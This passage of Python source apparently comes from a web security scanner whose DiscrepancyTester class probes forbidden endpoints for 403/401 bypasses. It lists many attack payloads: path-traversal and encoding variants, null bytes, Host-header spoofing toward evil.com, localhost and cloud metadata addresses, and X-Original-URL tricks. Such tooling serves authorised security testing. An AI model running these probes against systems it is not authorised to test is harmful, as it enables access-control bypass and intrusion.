                'headers': {'Upgrade-Insecure-Requests': '1'}
            },
            {
                'name': 'Protocol Header Confusion',
                'headers': {'X-Forwarded-Proto': 'https', 'Forwarded': 'proto=http'}
            }
        ]
        
        for test in header_tests:
            try:
                # Apply rate limiting
                self.rate_limiter.wait()

                # Use a new request to avoid session header pollution
                response = self.session.get(
                    self.forbidden_endpoint,
                    headers=test['headers'],
                    timeout=5,
                    allow_redirects=False
                )
                
                # Analyze results for potential bypass or leakage
                status = response.status_code
                content_len = len(response.content)

                # Check for bypass (status code change)
                if status not in [400, 401, 403, 404, 429]:
                    is_confirmed_bypass = status in [200, 201, 202, 204]
                    severity = 'CRITICAL' if is_confirmed_bypass else 'LOW'
                    disc_type = 'Header Confusion Bypass' if is_confirmed_bypass else 'Header Confusion Discrepancy'
                    label = '[~] Discrepancy Confirmed' if is_confirmed_bypass else '[~] Discrepancy (not a bypass)'
                    if not is_confirmed_bypass and severity == 'LOW':
                        continue
                    self.discrepancies.append({
                        'type': disc_type,
                        'test_name': test['name'],
                        'forbidden_url': self.forbidden_endpoint,
                        'headers': test['headers'],
                        'response_code': status,
                        'severity': severity,
                        'is_confirmed_bypass': is_confirmed_bypass,
                        'evidence': f"Status changed from 403 to {status}"
                    })
                    print(f"    {label}: {test['name']} -> {status}")
                
                # Check for Information Leakage (different response body length)
                # (Note: self.baseline_forbidden_size should be defined during discovery)
                if hasattr(self, 'baseline_forbidden_size') and abs(content_len - self.baseline_forbidden_size) > 100:
                    self.discrepancies.append({
                        'type': 'Header Confusion Leak',
                        'test_name': test['name'],
                        'forbidden_url': self.forbidden_endpoint,
                        'response_code': status,
                        'severity': 'MEDIUM',
                        'evidence': f"Response length change: {content_len} vs {self.baseline_forbidden_size}"
                    })
                    print(f"    [?] Potential Leakage: {test['name']} (Length changed)")

            except Exception:
                # print(f"    [x] Test failed: {test['name']} ({str(e)})")
                pass
    
    def test_method_confusion(self):
        """Test HTTP method parsing discrepancies - EXPANDED"""
        print("  🔬 Testing Method Confusion...")

        # EXPANDED: Added WebDAV methods
        methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS', 'HEAD', 'TRACE', 'CONNECT', 'PROPFIND', 'MKCOL']
        results = {}
        
        for method in methods:
            try:
                response = self.session.request(method, self.forbidden_endpoint, timeout=5)
                results[method] = response.status_code
                
                # If any method bypasses forbidden
                if response.status_code not in [401, 403, 405, 429]:
                    body_len = len(response.content)

                    if method == 'OPTIONS' and response.status_code == 200:
                        # OPTIONS 200 is normal CORS/preflight behaviour: body is
                        # typically empty and the response only carries Allow/CORS
                        # headers.  Only flag as a real bypass when the body is large
                        # enough to indicate that actual protected content was returned.
                        is_confirmed_bypass = body_len > 200
                        discrepancy_type = 'Method Confusion - OPTIONS'
                        note = (
                            'OPTIONS returned 200 with a non-trivial body — verify manually'
                            if is_confirmed_bypass else
                            'OPTIONS 200 with empty/tiny body: normal preflight, not a bypass'
                        )
                    elif method == 'TRACE' and response.status_code == 200:
                        # TRACE echoes the request back; this is an XST (Cross-Site
                        # Tracing) risk but does NOT grant access to the protected
                        # resource, so it is not a 403 bypass.
                        is_confirmed_bypass = False
                        discrepancy_type = 'TRACE Enabled (XST risk)'
                        note = 'TRACE is enabled — Cross-Site Tracing risk; not a 403 bypass'
                    else:
                        # Un bypass del 403/401 RECUPERA la risorsa protetta →
                        # 200 con contenuto reale (non la homepage/catch-all).
                        # 201/202/204 = creazione/accettazione/no-content: altra
                        # azione, non recupero (es. POST /api/users → 201 =
                        # registrazione, non un bypass). Vedi A1.
                        discrepancy_type = 'Method Confusion'
                        if response.status_code == 200 and body_len > 200 \
                                and not self._is_homepage_response(response):
                            is_confirmed_bypass = True
                            note = None
                        else:
                            is_confirmed_bypass = False
                            if response.status_code in (201, 202, 204):
                                note = (f'{method} {response.status_code}: azione/registrazione, '
                                        'non recupero della risorsa protetta — non è un bypass')
                            else:
                                note = ('homepage/catch-all servita o body minimo — non è un bypass')

                    entry = {
                        'type': discrepancy_type,
                        'method': method,
                        'forbidden_url': self.forbidden_endpoint,
                        'response_code': response.status_code,
                        'response_body_len': body_len,
                        'severity': 'HIGH' if is_confirmed_bypass else 'LOW',
                        'is_confirmed_bypass': is_confirmed_bypass,
                    }
                    if note:
                        entry['note'] = note
                    self.discrepancies.append(entry)

                    label = '~ Discrepancy Confirmed' if is_confirmed_bypass else '~ Discrepancy'
                    print(f"    {label}: {method} → {response.status_code}")
            except Exception as e:
                results[method] = f"Error: {str(e)}"
    
    def _fetch_homepage_fingerprint(self) -> Optional[Dict]:
        """
        Fetch the site root to build a fingerprint used for false-positive
        detection in path normalisation tests.

        Returns a dict with hashes and length, or None on failure.
        """
        try:
            parsed = urlparse(self.forbidden_endpoint or self.target_url)
            root_url = f"{parsed.scheme}://{parsed.netloc}/"
            resp = self.session.get(root_url, timeout=5, allow_redirects=True)
            body = resp.content
            stripped = re.sub(rb'\s+', b' ', body)
            return {
                'url': root_url,
                'status_code': resp.status_code,
                'content_length': len(body),
                'body_hash': hashlib.md5(body).hexdigest(),
                'body_hash_stripped': hashlib.md5(stripped).hexdigest(),
            }
        except Exception:
            return None

    def _is_homepage_response(self, response: requests.Response) -> bool:
        """
        Return True when the response looks like the site homepage.

        Used to filter path-normalisation false positives: variants such as
        '/admin/..' often get resolved to '/' by the server and return the
        homepage with HTTP 200 – that is NOT a real bypass. On SPA apps the same
        fingerprint also catches the catch-all (any unknown route serves
        index.html with 200), so an encoded path that does not actually resolve
        to the protected resource is correctly rejected.
        """
        return _response_matches_homepage(response.content, self._homepage_fingerprint)

    # A path variant's response status falls into one of three buckets. Only a
    # 2xx that serves (non-homepage) content is a real bypass; redirects and
    # rejections mean the access control held and are noise, not discrepancies.
    _PATH_BYPASS_CODES = frozenset({200, 201, 202, 204})
    _PATH_CONTROL_HELD_CODES = frozenset({
        301, 302, 303, 307, 308,            # redirect / canonicalisation
        400, 401, 403, 404, 405, 406, 429,  # client rejection
        500, 501, 502, 503, 504,            # server error / not implemented
    })

    @staticmethod
    def _classify_path_variant(status_code):
        """Classify a path-normalisation variant's response status.

        Returns:
            'bypass'       — 2xx: the variant served content (candidate bypass;
                             still subject to the homepage false-positive guard).
            'control_held' — redirect, client rejection or server error: the
                             forbidden resource was NOT served, so this is
                             noise, not a discrepancy. This is what used to spam
                             the list with 301/302/405/406/501 entries.
            'anomaly'      — any other unexpected code, surfaced for inspection
                             but not logged as a confirmed discrepancy.
        """
        if status_code in DiscrepancyTester._PATH_BYPASS_CODES:
            return 'bypass'
        if status_code in DiscrepancyTester._PATH_CONTROL_HELD_CODES:
            return 'control_held'
        return 'anomaly'

    def test_path_normalization(self):
        """Test path parsing discrepancies - EXPANDED"""
        print("  🔬 Testing Path Normalization...")

        # Extract path and query from forbidden endpoint
        parsed = urlparse(self.forbidden_endpoint)
        base_path = parsed.path
        original_query = parsed.query  # Preserve the forbidden endpoint's query

        path_variants = [
            base_path,
            base_path + '/',
            base_path + '//',
            base_path + '/.',
            base_path + '/./',
            base_path + '/../' + base_path.split('/')[-1],
            base_path.upper(),
            base_path.replace('/', '//'),
            urllib.parse.quote(base_path),
            urllib.parse.quote(base_path, safe=''),
            base_path + '%00',
            base_path + '?',
            base_path + '#',
            # EXPANDED: New path variants
            base_path.replace('/', '\\'),  # Backslash (Windows style)
            '\ufeff' + base_path,  # UTF-8 BOM
            base_path + ';',  # Path parameter separator
            base_path.replace('/', '%2F'),  # Encoded slash
            base_path + '%0a',  # Newline injection
            base_path.replace('/', '/./'),  # Dot segments
            base_path + '/..',
            base_path + '/../',
            base_path + '/./..',
            base_path + '/././',
            base_path + '/..;/',
            base_path + '/.;/',
            base_path + '/./;/',
            base_path.replace('/', '/././'),
            base_path + ';',
            base_path + ';/',
            base_path + ';jsessionid=ABC',
            base_path.replace('/', ';jsessionid=ABC/'),
            base_path + ';v=1',
            base_path + ';anything',
            base_path.replace('/', '\\'),
            base_path.replace('/', '\\\\'),
            base_path.replace('/', '/\\'),
            base_path.replace('/', '\\/'),
            base_path + '/..\\',
            base_path + '\\..\\',
            base_path + '.',
            base_path + '..',
            base_path + '...',
            base_path + '....//',
            base_path + '::$DATA',
            base_path + '?/',
            base_path + '??',
            base_path + '?.',
            base_path + ';/',
            base_path + '#/',
            base_path + '%23/',
            base_path + '::$INDEX_ALLOCATION'
        ]
        
        for variant in path_variants:
            try:
                # Preserve the forbidden endpoint's query string on variants
                # that do not already introduce their own '?'/'#' sentinel.
                if original_query and '?' not in variant and '#' not in variant:
                    test_url = f"{parsed.scheme}://{parsed.netloc}{variant}?{original_query}"
                else:
                    test_url = f"{parsed.scheme}://{parsed.netloc}{variant}"
                response = self.session.get(test_url, timeout=5, allow_redirects=False)
                status = response.status_code
                kind = self._classify_path_variant(status)

                # Redirects and rejections mean the control held — not a
                # discrepancy. Dropping them removes the 301/302/405/406/501
                # noise that used to flood the discrepancy list.
                if kind == 'control_held':
                    continue

                is_confirmed_bypass = kind == 'bypass'

                # False-positive guard: a 2xx that serves the homepage is NOT a
                # bypass – the server simply normalised the path back to '/'.
                if is_confirmed_bypass and self._is_homepage_response(response):
                    print(f"    ⚠️  False Positive (homepage served): {variant} → {status}")
                    continue

                self.discrepancies.append({
                    'type': 'Path Normalization',
                    'original_path': base_path,
                    'variant': variant,
                    'test_url': test_url,
                    'response_code': status,
                    'severity': 'HIGH' if is_confirmed_bypass else 'LOW',
                    'is_confirmed_bypass': is_confirmed_bypass,
                })
                label = '~ Discrepancy Confirmed' if is_confirmed_bypass else '~ Anomaly'
                print(f"    {label}: {variant} → {status}")
            except Exception:
                # best-effort: il fallimento di una singola sonda di rete non deve interrompere la scansione
                pass
    
    def test_protocol_confusion(self):
        """Test protocol version confusion"""
        print("  🔬 Testing Protocol Confusion...")
        
        # HTTP/1.1 vs HTTP/1.0
        try:
            # Force HTTP/1.0
            import http.client
            parsed = urlparse(self.forbidden_endpoint)
            conn = http.client.HTTPConnection(parsed.netloc) if parsed.scheme == 'http' else http.client.HTTPSConnection(parsed.netloc)
            
            conn.request("GET", parsed.path or '/', headers={'Host': parsed.netloc})
            response = conn.getresponse()
            
            if response.status not in [403, 401]:
                is_confirmed_bypass = response.status in [200, 201, 202, 204]
                self.discrepancies.append({
                    'type': 'Protocol Confusion',
                    'test': 'HTTP/1.0 vs HTTP/1.1',
                    'forbidden_url': self.forbidden_endpoint,
                    'response_code': response.status,
                    'severity': 'MEDIUM' if is_confirmed_bypass else 'LOW',
                    'is_confirmed_bypass': is_confirmed_bypass,
                })
                label = '~ Discrepancy Confirmed' if is_confirmed_bypass else '~ Discrepancy'
                print(f"    {label}: HTTP/1.0 → {response.status}")
            
            conn.close()
        except Exception:
            # best-effort: il fallimento di una singola sonda di rete non deve interrompere la scansione
            pass
    
    def test_encoding_confusion(self):
        """Test encoding confusion between layers"""
        print("  🔬 Testing Encoding Confusion...")
        
        parsed = urlparse(self.forbidden_endpoint)
        base_path = parsed.path
        
        encoding_variants = [
            urllib.parse.quote(base_path),
            urllib.parse.quote(urllib.parse.quote(base_path)),  # Double encoding
            base_path.replace('/', '%2f'),
            base_path.replace('/', '%252f'),  # Double encoded slash
            base_path.replace(' ', '%20').replace('%20', '+'),
            base_path.replace('/', '%2f'),
            base_path.replace('/', '%252f'),
            base_path.replace('/', '%2F'),
            base_path.replace('/', '%255c'),
            base_path.replace('/', '/%2e%2e/'),
            base_path.replace('/', '/.%2e/'),
            base_path.replace('/', '/%2e./'),
            base_path.replace('/', '%5c'),
            base_path.replace('/', '%255c'),
            base_path.replace('/', '\u2215'),   # Division slash
            base_path.replace('/', '\u2044'),   # Fraction slash
            base_path.replace('/', '\uff0f'),   # Fullwidth slash
            '\u200b' + base_path,               # Zero-width space
            base_path + '\u200b',
            '\ufeff' + base_path,
            base_path.replace('/', '%ef%bc%8f'),
            base_path + '/%3f',
            base_path + '/%23',
            base64.b64encode(base_path.encode()).decode()
        ]
        
        for variant in encoding_variants:
            try:
                test_url = f"{parsed.scheme}://{parsed.netloc}{variant}"
                response = self.session.get(test_url, timeout=5)
                
                if response.status_code not in [403, 401, 400, 404, 429]:
                    is_confirmed_bypass = response.status_code in [200, 201, 202, 204]
                    if not is_confirmed_bypass:
                        continue
                    self.discrepancies.append({
                        'type': 'Encoding Confusion',
                        'original_path': base_path,
                        'encoded_variant': variant,
                        'test_url': test_url,
                        'response_code': response.status_code,
                        'severity': 'HIGH' if is_confirmed_bypass else 'LOW',
                        'is_confirmed_bypass': is_confirmed_bypass,
                    })
                    label = '~ Discrepancy Confirmed' if is_confirmed_bypass else '~ Discrepancy'
                    print(f"    {label}: encoding → {response.status_code}")
            except Exception:
                # best-effort: il fallimento di una singola sonda di rete non deve interrompere la scansione
                pass

    def test_content_type_confusion(self):
        """Test Content-Type header discrepancies - NEW"""
        print("  🔬 Testing Content-Type Confusion...")

        content_type_tests = [
            {'Content-Type': 'text/plain'},
            {'Content-Type': 'application/json'},
            {'Content-Type': 'application/x-www-form-urlencoded'},
            {'Content-Type': 'multipart/form-data'},
            {'Content-Type': 'application/xml'},
            {'Content-Type': 'text/html'},
            {'Content-Type': 'application/octet-stream'},
            {'Content-Type': 'application/json; charset=utf-8'},
            {'Content-Type': 'application/json; charset=UTF-16'},
            {'Content-Type': 'text/plain; charset=UTF-7'},
            {'Content-Type': 'application/xml; charset=iso-8859-1'},
            {'Content-Type': 'text/html; charset=ascii'},
            {'Content-Type': 'application/json;boundary=foo'},
            {'Content-Type': 'Application/Json'},
            {'Content-Type': 'APPLICATION/JSON'},
            {'Content-Type': ' application/json'},
            {'Content-Type': 'application/json '},
            {'Content-Type': '\tapplication/json'},
            {'Content-Type': 'application/json\t'},
            {'Content-Type': 'application/json, text/plain'},
            {'Content-Type': 'text/plain, application/json'},
            {'Content-Type': 'application/json; text/plain'},
            {'Content-Type': 'application/javascript'},
            {'Content-Type': 'text/javascript'},
            {'Content-Type': 'application/x-json'},
            {'Content-Type': 'application/xml+soap'},
            {'Content-Type': 'application/soap+xml'},
            {'Content-Type': 'text/xml'},
            {'Content-Type': 'application/problem+json'},
            {'Content-Type': 'application/hal+json'},
            {'Content-Type': 'application/ld+json'},
            {'Content-Type': 'application/vnd.api+json'},
            {'Content-Type': 'application/vnd.github+json'},
            {'Content-Type': 'multipart/form-data; boundary=----WebKitFormBoundary'},
            {'Content-Type': 'multipart/form-data; boundary=foo'},
            {'Content-Type': 'multipart/form-data; boundary='},
            {'Content-Type': ''},
            {'Content-Type': ' '},
            {'Content-Type': ';'},
            {'Content-Type': '/'},
            {'Content-Type': 'application'},
            {'Content-Type': 'application/'},
            {'Content-Type': 'application/json\n'},
            {'Content-Type': 'application/json\r\n'},
            {'Content-Type': 'text/plain', 'Accept': 'application/json'},
            {'Content-Type': 'application/json', 'Accept': '*/*'}
        ]

        for headers in content_type_tests:
            try:
                response = self.session.post(self.forbidden_endpoint, headers=headers, data='test', timeout=5)

                if response.status_code not in [403, 401, 404, 405, 429]:
                    body_len = len(response.content)
                    # Confermato solo se RECUPERA la risorsa protetta: 200 con
                    # contenuto reale, non homepage/catch-all. 201/202/204 =
                    # creazione/no-content (POST crea: es. registrazione), non un
                    # bypass del 401/403 su GET — stessa disciplina di A1/A2.
                    is_confirmed_bypass = (
                        response.status_code == 200 and body_len > 200
                        and not self._is_homepage_response(response)
                    )
                    if not is_confirmed_bypass:
                        continue
                    ct = headers.get('Content-Type', '')
                    self.discrepancies.append({
                        'type': 'Content-Type Confusion',
                        'content_type': ct,
                        'headers': dict(headers),
                        'method': 'POST',
                        'forbidden_url': self.forbidden_endpoint,
                        'response_code': response.status_code,
                        'response_body_len': body_len,
                        'severity': 'HIGH',
                        'is_confirmed_bypass': True,
                    })
                    print(f"    ~ Discrepancy Confirmed: {ct} → {response.status_code}")
            except Exception:
                # best-effort: il fallimento di una singola sonda di rete non deve interrompere la scansione
                pass

    def test_host_header_attacks(self):
        """Test Host header manipulation - NEW"""
        print("  🔬 Testing Host Header Attacks...")

        parsed = urlparse(self.target_url)
        original_host = parsed.netloc

        host_variations = [
            {'Host': 'localhost'},
            {'Host': 'localhost.'},
            {'Host': '127.0.0.1'},
            {'Host': '127.0.0.1.'},
            {'Host': '[::1]'},
            {'Host': '0.0.0.0'},
            {'Host': f'{original_host}:80'},
            {'Host': f'{original_host}:443'},
            {'Host': f'{original_host}:8080'},
            {'Host': f'{original_host}:8443'},
            {'Host': f'{original_host}:'},
            {'Host': f'{original_host}:443@evil.com'},
            {'Host': f'{original_host}@evil.com'},
            {'Host': f'evil.com@{original_host}'},
            {'Host': f'{original_host}%40evil.com'},
            {'Host': f'{original_host}@127.0.0.1'},
            {'Host': f'{original_host}.'},
            {'Host': f'.{original_host}'},
            {'Host': f'www.{original_host}'},
            {'Host': f'{original_host}.evil.com'},
            {'Host': original_host.replace('a', 'а')},  # Cyrillic a
            {'Host': f'xn--{original_host}'},
            {'Host': original_host.upper()},
            {'Host': original_host.swapcase()},
            {'Host': f' {original_host}'},
            {'Host': f'{original_host} '},
            {'Host': f'\t{original_host}'},
            {'Host': 'evil.com'},
            {'Host': original_host, 'X-Forwarded-Host': 'evil.com'},
            {'Host': original_host, 'X-Forwarded-Host': 'localhost'},
            {'Host': original_host, 'X-Forwarded-Server': 'evil.com'},
            {'Host': original_host, 'X-Original-Host': 'evil.com'},
            {'Host': original_host, 'X-Host': 'evil.com'},
            {'Host': original_host, 'Forwarded': 'host=evil.com'},
            {'Host': original_host, 'Forwarded': 'for=127.0.0.1;host=evil.com'},
            {'Host': '[::ffff:127.0.0.1]'},
            {'Host': '[::ffff:7f00:1]'},
            {'Host': f'{original_host}\x00.evil.com'},
            {'Host': f'{original_host}%00.evil.com'},
            {'Host': '169.254.169.254'},
            {'Host': 'metadata.google.internal'}

        ]

        for headers in host_variations:
            try:
                response = self.session.get(self.forbidden_endpoint, headers=headers, timeout=5)

                # 400 Bad Request  → server correctly rejected the malformed Host
                # 421 Misdirected Request → server correctly refused the wrong-host request
                # Both are expected security behaviour, not exploitable discrepancies.
                if response.status_code not in [400, 401, 403, 404, 421, 429]:
                    self.discrepancies.append({
                        'type': 'Host Header Attack',
                        'headers': headers,
                        'forbidden_url': self.forbidden_endpoint,
                        'response_code': response.status_code,
                        'severity': 'CRITICAL' if response.status_code == 200 else 'HIGH'
                    })
                    print(f"    ✅ Discrepancy found: {headers} → {response.status_code}")
            except Exception:
                # best-effort: il fallimento di una singola sonda di rete non deve interrompere la scansione
                pass

    # Advanced Discrepancy Tests
    def test_parser_state_confusion(self):
        """Test parser state machine desynchronization"""
        print("  🔄 Testing Parser State Machine Confusion...")

        # HTTP/2 Pseudo-Header Injection
        try:
            headers = {
                ':method': 'GET',
                ':path': '/admin',
                ':authority': 'internal.backend',
                ':scheme': 'https',
                'x-override-method': 'POST'
            }

            response = self.session.get(self.forbidden_endpoint, headers=headers, timeout=5)

            if response.status_code != 400:  # Should fail with pseudo-headers in HTTP/1.1
                severity, cvss = self.calculate_severity('Parser State Confusion', response.status_code)
                discrepancy = {
                    'type': 'Parser State Confusion',
                    'subtype': 'H2 Pseudo-Header Injection',
                    'description': 'HTTP/2 pseudo-headers accepted in HTTP/1.1 context',
                    'headers': headers,
                    'response_code': response.status_code,
                    'severity': severity,
                    'cvss_score': cvss
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Parser State", f"[{severity}] H2 pseudo-header confusion (CVSS: {cvss})")
        except:
            pass

        # WebSocket Upgrade State Confusion
        try:
            ws_headers = {
                'Upgrade': 'websocket',
                'Connection': 'Upgrade',
                'Sec-WebSocket-Key': 'dGhlIHNhbXBsZSBub25jZQ==',
                'Sec-WebSocket-Version': '13'
            }

            self.session.get(self.forbidden_endpoint, headers=ws_headers, timeout=2)
            test_endpoint = self.discovered_forbidden_endpoint or f"{self.target_url}/admin"
            response2 = self.session.get(test_endpoint, timeout=2)

            if response2.status_code == 200:
                discrepancy = {
                    'type': 'Parser State Confusion',
                    'subtype': 'WebSocket State Leak',
                    'description': 'Parser state leaked between WebSocket and HTTP',
                    'evidence': 'Admin path accessible after WebSocket attempt'
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Parser State", "WebSocket state leak")
        except:
            pass

    def test_buffer_boundary_discrepancies(self):
        """Test buffer boundary confusion"""
        print("  📊 Testing Buffer Boundary Discrepancies...")

        # Header Buffer Boundary Test
        try:
            large_header_value = 'A' * 8192
            headers = {
                'X-Large-Header': large_header_value[:8000],
                'X-Secret': 'admin'
            }

            response = self.session.get(self.forbidden_endpoint, headers=headers, timeout=5)

            if response.status_code in [200, 413, 431]:
                discrepancy = {
                    'type': 'Buffer Boundary',
                    'subtype': 'Header Buffer Overflow',
                    'description': 'Headers at 8KB boundary processed differently',
                    'buffer_size': 8192,
                    'response_code': response.status_code
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Buffer Boundary", "8KB header boundary")
        except:
            pass

        # URL Length Boundary Test
        # Issue #83: require a REAL differential vs the target root baseline.
        # A random /A×N/../admin on a server that happens to 404 on unknown
        # paths is not a buffer-boundary discrepancy — it's that the server
        # already 404s on any unknown path. Only count it when the response
        # status DIFFERS from what the same server returns for a normal URL.
        try:
            baseline_status = self._baseline_status_for(self.target_url + '/')
            for size in [2048, 4096, 8192]:
                long_path = '/' + 'A' * (size - 20) + '/../admin'
                response = self.session.get(f"{self.target_url}{long_path}", timeout=5)

                if response.status_code == 414:
                    # Server rejected the long URL — no discrepancy, expected.
                    continue
                if baseline_status is not None and response.status_code == baseline_status:
                    # Same as baseline — not a parser discrepancy, just that the
                    # server's generic handler kicked in for both.
                    continue
                discrepancy = {
                    'type': 'Buffer Boundary',
                    'subtype': 'URL Length Limit',
                    'description': f'URL at {size} bytes → {response.status_code} '
                                   f'(baseline was {baseline_status})',
                    'buffer_size': size,
                    'response_code': response.status_code,
                    'baseline_status': baseline_status,
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Buffer Boundary",
                                   f"{size} byte URL accepted "
                                   f"({response.status_code} vs baseline {baseline_status})")
        except:
            pass

    def _make_path_encoding_variants(self, path: str) -> List[Tuple[str, str]]:
        """
        Generate character-level and structural encoding bypass variants for *path*.
        All variants are root-relative paths (start with '/') and are tested against
        the target origin (scheme + host), NOT appended to the forbidden endpoint.
        """
        import urllib.parse as _up

        if not path or path == '/':
            return []

        seen: set = set()
        variants: List[Tuple[str, str]] = []

        def add(name: str, variant: str) -> None:
            if variant and variant not in seen and variant != path:
                seen.add(variant)
                variants.append((name, variant))

        # --- Character-level: encode first alpha char in all common schemes ---
        for i, ch in enumerate(path):
            if ch.isalpha():
                add('Hex lower',          path[:i] + f'%{ord(ch):02x}' + path[i+1:])
                add('Hex upper',          path[:i] + f'%{ord(ch):02X}' + path[i+1:])
                add('Unicode IIS lower',  path[:i] + f'%u{ord(ch):04x}' + path[i+1:])
                add('Unicode IIS upper',  path[:i] + f'%U{ord(ch):04x}' + path[i+1:])
                add('Octal',              path[:i] + f'%0{oct(ord(ch))[2:]}' + path[i+1:])
                add('Decimal',            path[:i] + f'%{ord(ch)}' + path[i+1:])
                break

        # --- Double / triple encoding of the full path ---
        single_enc = _up.quote(path, safe='/')
        double_enc = single_enc.replace('%', '%25')
        triple_enc = double_enc.replace('%', '%25')
        add('Double encoded',  double_enc)
        add('Triple encoded',  triple_enc)

        # --- Slash representation bypasses ---
        add('Encoded slash',            path.replace('/', '%2f'))
        add('Double encoded slash',     path.replace('/', '%252f'))
        add('Backslash encoded',        path.replace('/', '%5c'))
        add('Backslash double encoded', path.replace('/', '%255c'))
        add('Unicode division slash',   path.replace('/', '%e2%88%95'))
        add('Unicode fullwidth slash',  path.replace('/', '%ef%bc%8f'))
        add('Unicode fraction slash',   path.replace('/', '%e2%81%84'))
        add('Overlong UTF-8 slash',     path.replace('/', '%c0%af'))
        add('Overlong UTF-8 dot-slash', path.replace('/', '%c0%ae%c0%ae%c0%af'))

        # --- Dot-segment traversal (only when path has ≥2 segments) ---
        if '/' in path[1:]:
            parent, leaf = path.rsplit('/', 1)
            add('Dot bypass',             parent + '/./' + leaf)
            add('Dot-dot bypass',         parent + '/../' + leaf)
            add('Encoded dot-dot',        parent + '/%2e%2e/' + leaf)
            add('Double encoded dot-dot', parent + '/%252e%252e/' + leaf)
            add('Mixed dot',              parent + '/.%2e/' + leaf)
            add('Double slash segment',   path.replace('/', '//'))

        # --- Trailing terminators appended to the path ---
        for suffix_name, suffix in [
            ('Null byte',             '%00'),
            ('Double encoded null',   '%2500'),
            ('Tab',                   '%09'),
            ('Newline',               '%0a'),
            ('CRLF',                  '%0d%0a'),
            ('Encoded question mark', '%3f'),
            ('Encoded hash',          '%23'),
            ('Encoded semicolon',     '%3b'),
        ]:
            add(suffix_name + ' append', path + suffix)

        return variants

    def test_nested_encoding_confusion(self):
        """Test nested encoding state stack confusion"""
        print("  🔢 Testing Nested Encoding Confusion...")

        # Parse the actual forbidden endpoint so all tests target the right path
        parsed_fe = urlparse(self.forbidden_endpoint)
        origin = f"{parsed_fe.scheme}://{parsed_fe.netloc}"
        forbidden_path = parsed_fe.path or '/'

        # Mixed UTF-8 and UTF-16 BOM switching (sent as request body)
        try:
            bom_payload = b'\xef\xbb\xbf' + forbidden_path.encode() + b'\xff\xfe'
            response = self.session.get(
                self.forbidden_endpoint,
                data=bom_payload,
                headers={'Content-Type': 'text/plain'},
                timeout=5
            )

            # Issue #83: require differential vs forbidden_endpoint baseline.
            # A 403 on BOM-switched URL matches a 403 on the plain forbidden
            # endpoint — that's the server consistently blocking, not a BOM
            # parser difference.
            bom_baseline = self._baseline_status_for(self.forbidden_endpoint)
            if (response.status_code != 400
                    and (bom_baseline is None or response.status_code != bom_baseline)):
                discrepancy = {
                    'type': 'Nested Encoding',
                    'subtype': 'BOM Switching',
                    'description': f'Mixed BOM encoding on {forbidden_path} → '
                                   f'{response.status_code} (baseline was {bom_baseline})',
                    'payload': f'UTF-8 BOM + {forbidden_path} + UTF-16 BOM',
                    'forbidden_url': self.forbidden_endpoint,
                    'response_code': response.status_code,
                    'baseline_status': bom_baseline,
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Encoding",
                                   f"BOM switching accepted "
                                   f"({response.status_code} vs baseline {bom_baseline})")
        except:
            pass

        # Percent-Encoding bypass variants derived from the actual forbidden path
        encoding_variations = self._make_path_encoding_variants(forbidden_path)

        for name, path in encoding_variations:
            try:
                test_url = f"{origin}{path}"
                response = self.session.get(test_url, timeout=5)
                if response.status_code == 200:
                    discrepancy = {
                        'type': 'Nested Encoding',
                        'subtype': f'{name} Encoding',
                        'description': f'{name} encoding bypass for {forbidden_path}',
                        'encoded_path': path,
                        'test_url': test_url,
                        'forbidden_url': self.forbidden_endpoint,
                        'response_code': response.status_code
                    }
                    self.chain_map['discrepancies'].append(discrepancy)
                    self.log_discovery("Discrepancy", "Encoding", f"{name} encoding accepted")
            except:
                pass

        # --- Extension-level suffix bypass mutations ---
        # Testano mutazioni applicate direttamente sull'endpoint (non su un sub-path).
        # Coprono il pattern %2500 (double-encoded null byte) documentato su Juice Shop
        # e su report BBP per file-type filter bypass in Express/nginx.
        ext_suffix_mutations = [
            ('Double-encoded null + .md',  '%2500.md'),
            ('Double-encoded null + .jpg', '%2500.jpg'),
            ('Raw null byte + .md',        '%00.md'),
            ('Encoded newline + .md',      '%0a.md'),
            ('Encoded tab + .md',          '%09.md'),
            ('Encoded space + .md',        '%20.md'),
            ('Encoded hash + .md',         '%23.md'),
            ('Trailing dot',               '.'),
            ('Trailing dot-dot',           '..'),
            ('Encoded null only',          '%2500'),
            ('Encoded null + .html',       '%2500.html'),
        ]

        for name, suffix in ext_suffix_mutations:
            try:
                test_url = f"{self.forbidden_endpoint}{suffix}"
                response = self.session.get(test_url, timeout=5)
                if response.status_code == 200:
                    discrepancy = {
                        'type': 'Nested Encoding',
                        'subtype': 'Extension Suffix Bypass',
                        'description': f'Extension bypass via suffix: {suffix!r}',
                        'test_url': test_url,
                        'encoded_path': suffix,
                        'response_code': response.status_code,
                        'forbidden_url': self.forbidden_endpoint,
                        'variant': suffix,
                        'severity': 'HIGH',
                    }
                    self.chain_map['discrepancies'].append(discrepancy)
                    self.log_discovery("Discrepancy", "Encoding",
                                       f"Extension suffix bypass ({name}): {test_url}")
            except:
                pass

    def test_protocol_tunneling_discrepancies(self):
        """Test protocol nesting confusion"""
        print("  🔀 Testing Protocol Tunneling Discrepancies...")

        # HTTP in HTTP (Absolute URI)
        try:
            response = self.session.request(
                'GET',
                f"{self.forbidden_endpoint}",
                headers={
                    'Host': 'public.site',
                    'X-Original-URL': 'http://internal.backend/admin'
                },
                timeout=5
            )

            if 'admin' in response.text.lower() or response.status_code == 200:
                discrepancy = {
                    'type': 'Protocol Tunneling',
                    'subtype': 'Absolute URI Confusion',
                    'description': 'Internal URL accessible via header',
                    'technique': 'X-Original-URL header',
                    'response_code': response.status_code
                }
                self.chain_map['discrepancies'].append(discrepancy)
                self.log_discovery("Discrepancy", "Protocol Tunneling", "Absolute URI confusion")
        except:
            pass

        # Multiple Protocol Upgrades
        try:
            headers = {
                'Upgrade': 'websocket, h2c, spdy/3.1',
                'Connection': 'Upgrade'
            }

            response = self.session.get(self.forbidden_endpoint, headers=headers, timeout=5)

            # Issue #83: require differential vs forbidden_endpoint baseline.
            # "Accepted" means the response behaved differently than it would
            # for a plain request — not just "server didn't return 400/426".
            upg_baseline = self._baseline_status_for(self.forbidden_endpoint)
            if (response.status_code not in [400, 426]
                    and (upg_baseline is None or response.status_code != upg_baseline)):
                discrepancy = {
                    'type': 'Protocol Tunneling',
